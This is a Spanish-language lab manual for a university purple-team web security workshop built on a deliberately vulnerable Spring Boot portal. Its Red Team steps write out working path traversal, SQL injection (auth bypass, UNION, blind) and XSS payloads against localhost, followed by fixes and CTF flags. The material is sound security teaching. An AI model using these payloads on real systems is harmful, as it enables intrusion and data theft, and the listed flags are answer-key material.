# Manual de Laboratorio — Taller de Seguridad Web UNSL (Purple Team)

Guía práctica para las **3 jornadas (9 horas)** del **Taller de Seguridad en Aplicaciones Web** de la **Escuela de Informática — Universidad Nacional de San Luis (UNSL)**.

El laboratorio sigue una metodología **Purple Team**:
- **Red Team**: comprender y explotar vulnerabilidades reales en un portal académico simulado (SIU Guaraní).
- **Blue Team**: analizar el código fuente en Java/Spring Boot, aplicar remediaciones seguras y verificarlas con pruebas automatizadas.

---

## 00 // Puesta en marcha del entorno

### Opción A: Docker Compose en tu máquina (recomendada)
Requiere **Docker Desktop** o **Docker Engine + Compose v2** (no necesitás instalar JDK ni Maven en tu computadora):

1. **Clonar el repositorio**:
   ```bash
   git clone https://github.com/eliasdelcastillo04/escuela-de-informatica-ciberseguridad-unsl.git
   cd escuela-de-informatica-ciberseguridad-unsl
   ```

2. **Modificar el código y probar en vivo (modo desarrollo)**:
   Monta tu carpeta local dentro del contenedor con recarga automática (`spring-boot-devtools`):
   ```bash
   # Asegurate de detener el contenedor estándar si estaba corriendo
   docker compose down

   # Levantar solo el servidor en modo dev (puerto 8080)
   docker compose --profile dev up ciberlab-dev
   ```
   - Abrí `http://localhost:8080` en tu navegador.
   - Al guardar cambios en los controladores dentro de `src/main/java/edu/unsl/ciberlab/controller/`, la aplicación se recarga automáticamente:
     - `src/main/java/edu/unsl/ciberlab/controller/FileController.java` (CWE-22: Path Traversal)
     - `src/main/java/edu/unsl/ciberlab/controller/UserController.java` (CWE-89: SQL Injection)
     - `src/main/java/edu/unsl/ciberlab/controller/ProfileController.java` (CWE-79: XSS)
   - Para validar tus cambios con la suite de pruebas (en otra terminal):
     ```bash
     docker compose --profile dev exec ciberlab-dev mvn test
     ```

3. **Desplegar el contenedor compilado con tus cambios**:
   ```bash

   # Detener modo dev (si estaba corriendo), recompilar el JAR y levantar en segundo plano
   docker compose --profile dev down
   docker compose up --build -d

   # Ver logs en tiempo real / detener
   docker compose logs -f
   docker compose down
   ```

### Opción B: Ejecución nativa o GitHub Codespaces
- **Nativo (JDK 17+)**:
  ```bash
  ./mvnw spring-boot:run
  ```
- **GitHub Codespaces**: Abrí un Codespace sobre `main`, ejecutá `./mvnw spring-boot:run` en la terminal integrada y abrí el puerto `8080` desde la pestaña **Ports** (ver [GUIA_ALUMNOS_CODESPACES.md](GUIA_ALUMNOS_CODESPACES.md)). Incluye `spring-boot-devtools` para recarga rápida al editar archivos `.java` en `src/main/java/edu/unsl/ciberlab/controller/`.

### Accesos y verificación
- **Portal SIU Guaraní**: `http://localhost:8080`
- **Terminal Retro CTF (Día 3)**: `http://localhost:8080/ctf.html` (se habilita cuando el docente libera la competencia)
- **Suite de pruebas**:
  ```bash
  ./mvnw test
  ```

> **Nota sobre el simulador de Modo Seguro:** En la interfaz web, el interruptor `Modo vulnerable / Modo seguro (referencia)` está dentro del modal **Docente y ayuda** (protegido con clave de cátedra). Durante la cursada, los alumnos trabajan sobre el modo vulnerable y aplican sus propios parches directamente en los controladores Java (`FileController.java`, `UserController.java`, `ProfileController.java`).

---

## 01 // Día 1 — CWE-22: Path Traversal (`Validador de Certificados`)

### Objetivo
El módulo **Validador de Certificados** permite listar (`GET /api/files/list`) y descargar constancias públicas mediante:
```http
GET /api/files/download?filename=politica_seguridad.txt
```
En `FileController.java` (modo vulnerable), el servidor concatena `filename` sobre `storage/public/` sin normalizar ni validar límites canónicos.

### Fase Red Team — Escape de directorio
1. Usá secuencias relativas `../` para salir de `storage/public/` y leer `storage/confidential/flag.txt`:
   ```bash
   curl -i "http://localhost:8080/api/files/download?filename=../confidential/flag.txt&mode=vuln"
   ```
2. **Qué revela `flag.txt`**:
   - Motor `H2 In-Memory Database Engine v2.2.224` y esquema de la tabla `users` (`id, username, password, email, role, ssn, active`).
   - Pistas internas sobre `/api/users/search` (SQLi) y `/api/profile/greet` (XSS).
   - **Flag Red Team**: `FLAG{UNSL_PURPLE_TEAM_PATH_TRAVERSAL_MASTERED_2026}`.
3. *(Aislamiento del laboratorio)*: El sandbox confina las lecturas a `storage/` (máximo 64 KB), por lo que rutas absolutas del sistema como `/etc/passwd` son bloqueadas incluso en `mode=vuln`.


### Fase Blue Team — Contención (`FileController.java`)
  - `src/main/java/edu/unsl/ciberlab/controller/FileController.java` (CWE-22: Path Traversal)

Busque las siguientes lineas 
```java
Path publicRoot = storageRoot.resolve("public");
Path target = publicRoot.resolve(filename).normalize();
// "../confidential/flag.txt" escapa de public/
```

Aplicar normalización canónica con `java.nio.file.Path` y verificar prefijo estricto:
```java
Path baseDir = getStorageRoot().resolve("public").toAbsolutePath().normalize();
Path targetPath = baseDir.resolve(filename).normalize();
if (!targetPath.startsWith(baseDir)) {
    return ResponseEntity.status(HttpStatus.FORBIDDEN).body(...);
}
```
- **Flag Blue Team**: `FLAG{UNSL_CANONICAL_PATH_BOUNDARY_2026}` (al validar `mode=safe` con HTTP `403`).

---

## 02 // Día 1 y Día 2 — CWE-89: SQL Injection (`Acceso y directorio`)

### Parte 1 (Día 1): Bypass de autenticación en Login (`POST /api/users/login`)
En modo vulnerable, el login interpola directamente `username` y `password` en la sentencia SQL:
```sql
SELECT id, username, role, email FROM users WHERE username = '<USUARIO>' AND password = '<CLAVE>'
```
*(Credencial de referencia válida para pruebas normales: `agomez` / `GomezPass#2026`)*.

#### Fase Red Team — Auth Bypass
Inyectá un payload booleano que cierre la comilla y comente el resto de la consulta:
```bash
curl -s -X POST http://localhost:8080/api/users/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"' OR '1'='1'--\",\"password\":\"x\",\"mode\":\"vuln\"}"
```
- **Impacto**: Se omite la validación de contraseña y se inicia sesión sin credenciales válidas.
- **Flag Red Team**: `FLAG{UNSL_SQLI_AUTH_BYPASS_2026}`.

### Parte 2 (Día 2): UNION-Based & Blind SQLi
1. **Buscador del directorio (`GET /api/users/search?username=...`)**:
   Permite extraer la tabla secundaria `audit_secrets` (4 columnas + 1 literal para empatar las 5 columnas de la consulta original):
   ```text
   ' UNION SELECT id, code_name, secret_value, classification, 'x' FROM audit_secrets--
   ```
   - **Flag UNION**: `FLAG{UNSL_SQLI_UNION_EXTRACTION_2026}`.
2. **Verificador silencioso (`GET /api/users/check?username=...`)**:
   Permite inferencia booleana (Blind SQLi) comparando respuestas verdaderas vs. falsas:
   - Verdadero: `agomez' AND '1'='1`
   - Falso: `agomez' AND '1'='2`

> **Protección multi-alumno:** Las consultas vulnerables se ejecutan con un usuario H2 de solo lectura (`CIBERLAB_RO`) y `queryTimeout = 2` s, bloqueando sentencias destructivas (`DROP TABLE`, `SHUTDOWN`) y evitando bloqueos del pool.

### Fase Blue Team — Contención (`UserController.java`)
Separar código SQL y datos mediante `PreparedStatement` y aplicar principio de mínimo privilegio (no proyectar `password` ni `ssn`):
```java
String sqlSafe = "SELECT id, username, role, email FROM users WHERE username = ?";
PreparedStatement pstmt = conn.prepareStatement(sqlSafe);
pstmt.setString(1, username);
```
- **Flag Blue Team**: `FLAG{UNSL_PREPARED_STATEMENT_DEFENDER_2026}`.

---

## 03 // Día 2 — CWE-79: Cross-Site Scripting (`Mi Perfil`)

### Fase Red Team — Reflected & Stored XSS
1. **XSS Reflejado (`GET /api/profile/greet?name=...`)**:
   El parámetro `name` se inserta sin escape en la respuesta HTML:
   ```bash
   curl -i "http://localhost:8080/api/profile/greet?name=%3Cimg%20src%3Dx%20onerror%3D%22alert(window.__SIU_DEMO_SESSION__)%22%3E&mode=vuln"
   ```
   - **Flag Red Team**: `FLAG{UNSL_XSS_DOM_INJECTION_ALERT_2026}`.
2. **XSS Almacenado (`POST /api/profile/notes` y `GET /api/profile/notes`)**:
   Las observaciones guardadas en el perfil se renderizan sin sanitizar en el DOM en modo vulnerable. Las notas están aisladas por sesión mediante la cabecera `X-Lab-Session` para no afectar a otros estudiantes.
   - **Flag Red Team**: `FLAG{UNSL_STORED_XSS_PERSISTENT_2026}`.

### Fase Blue Team — Contención (`ProfileController.java`)
1. Codificación contextual en servidor con **OWASP Java Encoder** (`Encode.forHtml(name)`) y renderizado seguro con `textContent` en el cliente.
2. Cabeceras de defensa en profundidad:
   ```http
   Content-Security-Policy: default-src 'self'; script-src 'none'; object-src 'none';
   X-Content-Type-Options: nosniff
   ```
- **Flag Blue Team**: `FLAG{UNSL_CSP_CONTEXTUAL_ENCODING_2026}`.

---

## 04 // Día 3 — Competencia CTF (`/ctf.html`)

Cuando el docente habilita la jornada desde **Control docente**, se desbloquea la terminal CTF en `http://localhost:8080/ctf.html` con una cadena progresiva de 6 retos (`/api/ctf/chain`):
1. `m1-red` (`CWE-22`): Lectura de `storage/confidential/flag.txt`.
2. `ctf-backup` (`CWE-22`): Lectura del respaldo `storage/confidential/ctf_day3_audit.txt` (`FLAG{UNSL_CTF_DAY3_HIDDEN_BACKUP_2026}`).
3. `m2-red` (`CWE-89`): Auth Bypass en `/api/users/login` o `/api/users/search`.
4. `ctf-schema` (`CWE-89`): Extracción de `CTF_DAY3_DB_KEY` en `audit_secrets` (`FLAG{UNSL_CTF_DAY3_SCHEMA_HUNTER_2026}`).
5. `m3-red` (`CWE-79`): XSS Reflejado en `/api/profile/greet`.
6. `m1-blue` (`BLUE`): Validación de contención canónica (`mode=safe` devolviendo HTTP `403`).

---

## 05 // Verificación automatizada

Antes de dar por finalizada cualquier remediación en los controladores, ejecutá la suite completa de pruebas:
```bash
./mvnw clean test
```
Debe pasar el total de aserciones de `CiberlabSecurityTests` (`15/15`).
